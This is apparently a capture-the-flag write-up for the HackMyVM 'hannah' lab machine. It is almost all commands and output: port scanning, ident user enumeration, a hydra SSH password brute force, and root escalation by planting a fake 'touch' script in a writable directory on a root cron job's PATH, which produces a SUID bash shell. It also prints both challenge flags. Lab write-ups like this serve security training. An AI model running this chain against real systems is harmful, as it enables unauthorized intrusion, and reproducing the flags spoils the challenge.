---
date: 2025-03-13T19:19:51+08:00
title : 'HackMyVM-hannah'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.143.191 -p 22,80,113 -o nmapscan/nmap_tcp

PORT    STATE SERVICE VERSION
22/tcp  open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
|_auth-owners: root
| ssh-hostkey:
|   3072 5f:1c:78:36:99:05:32:09:82:d3:d5:05:4c:14:75:d1 (RSA)
|   256 06:69:ef:97:9b:34:d7:f3:c7:96:60:d1:a1:ff:d8:2c (ECDSA)
|_  256 85:3d:da:74:b2:68:4e:a6:f7:e5:f5:85:40:90:2e:9a (ED25519)
80/tcp  open  http    nginx 1.18.0
|_http-title: Site doesn't have a title (text/html).
| http-robots.txt: 1 disallowed entry
|_/enlightenment
|_auth-owners: moksha
|_http-server-header: nginx/1.18.0
113/tcp open  ident?
|_auth-owners: root
MAC Address: 08:00:27:6F:D5:4C (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ ident-user-enum 192.168.143.191 113 80 22
ident-user-enum v1.0 ( http://pentestmonkey.net/tools/ident-user-enum )

192.168.143.191:113     root
192.168.143.191:80      moksha
192.168.143.191:22      root

$ hydra -l moksha -P /usr/share/wordlists/rockyou.txt ssh://192.168.143.191 -I
[22][ssh] host: 192.168.143.191   login: moksha   password: hannah

$ ssh moksha@192.168.143.191
moksha@192.168.143.191's password: hannah

moksha@hannah:~$ id
uid=1000(moksha) gid=1000(moksha) grupos=1000(moksha),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),108(netdev)

moksha@hannah:~$ cat user.txt
HMVGGHFWP2023

moksha@hannah:~$ ./linpeas.sh
...
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/media:/bin:/usr/sbin:/usr/bin

* * * * * root touch /tmp/enlIghtenment
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
...

moksha@hannah:~$ ./pspy64
...
2025/03/13 12:58:01 CMD: UID=0     PID=12666  | /bin/sh -c touch /tmp/enlIghtenment
...

moksha@hannah:/media$ echo 'cp /bin/bash /tmp/bash;chmod +s /tmp/bash' > touch
moksha@hannah:/media$ chmod +x touch
moksha@hannah:/media$ cd /tmp/
moksha@hannah:/tmp$ ls -la
total 1244
drwxrwxrwt  9 root root    4096 mar 13 12:58 .
drwxr-xr-x 18 root root    4096 ene  4  2023 ..
-rwsr-sr-x  1 root root 1234376 mar 13 12:58 bash
-rw-r--r--  1 root root       0 mar 13 12:57 enlIghtenment
drwxrwxrwt  2 root root    4096 mar 13 12:17 .font-unix
drwxrwxrwt  2 root root    4096 mar 13 12:17 .ICE-unix
drwx------  3 root root    4096 mar 13 12:17 systemd-private-80fcd5cab46e44ba824dc0b360249023-systemd-logind.service-JS7vij
drwx------  3 root root    4096 mar 13 12:17 systemd-private-80fcd5cab46e44ba824dc0b360249023-systemd-timesyncd.service-cFxh6i
drwxrwxrwt  2 root root    4096 mar 13 12:17 .Test-unix
drwxrwxrwt  2 root root    4096 mar 13 12:17 .X11-unix
drwxrwxrwt  2 root root    4096 mar 13 12:17 .XIM-unix
moksha@hannah:/tmp$ ./bash -p
bash-5.1# id
uid=1000(moksha) gid=1000(moksha) euid=0(root) egid=0(root) grupos=0(root),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),108(netdev),1000(moksha)

bash-5.1# cat root.txt
HMVHAPPYNY2023
```
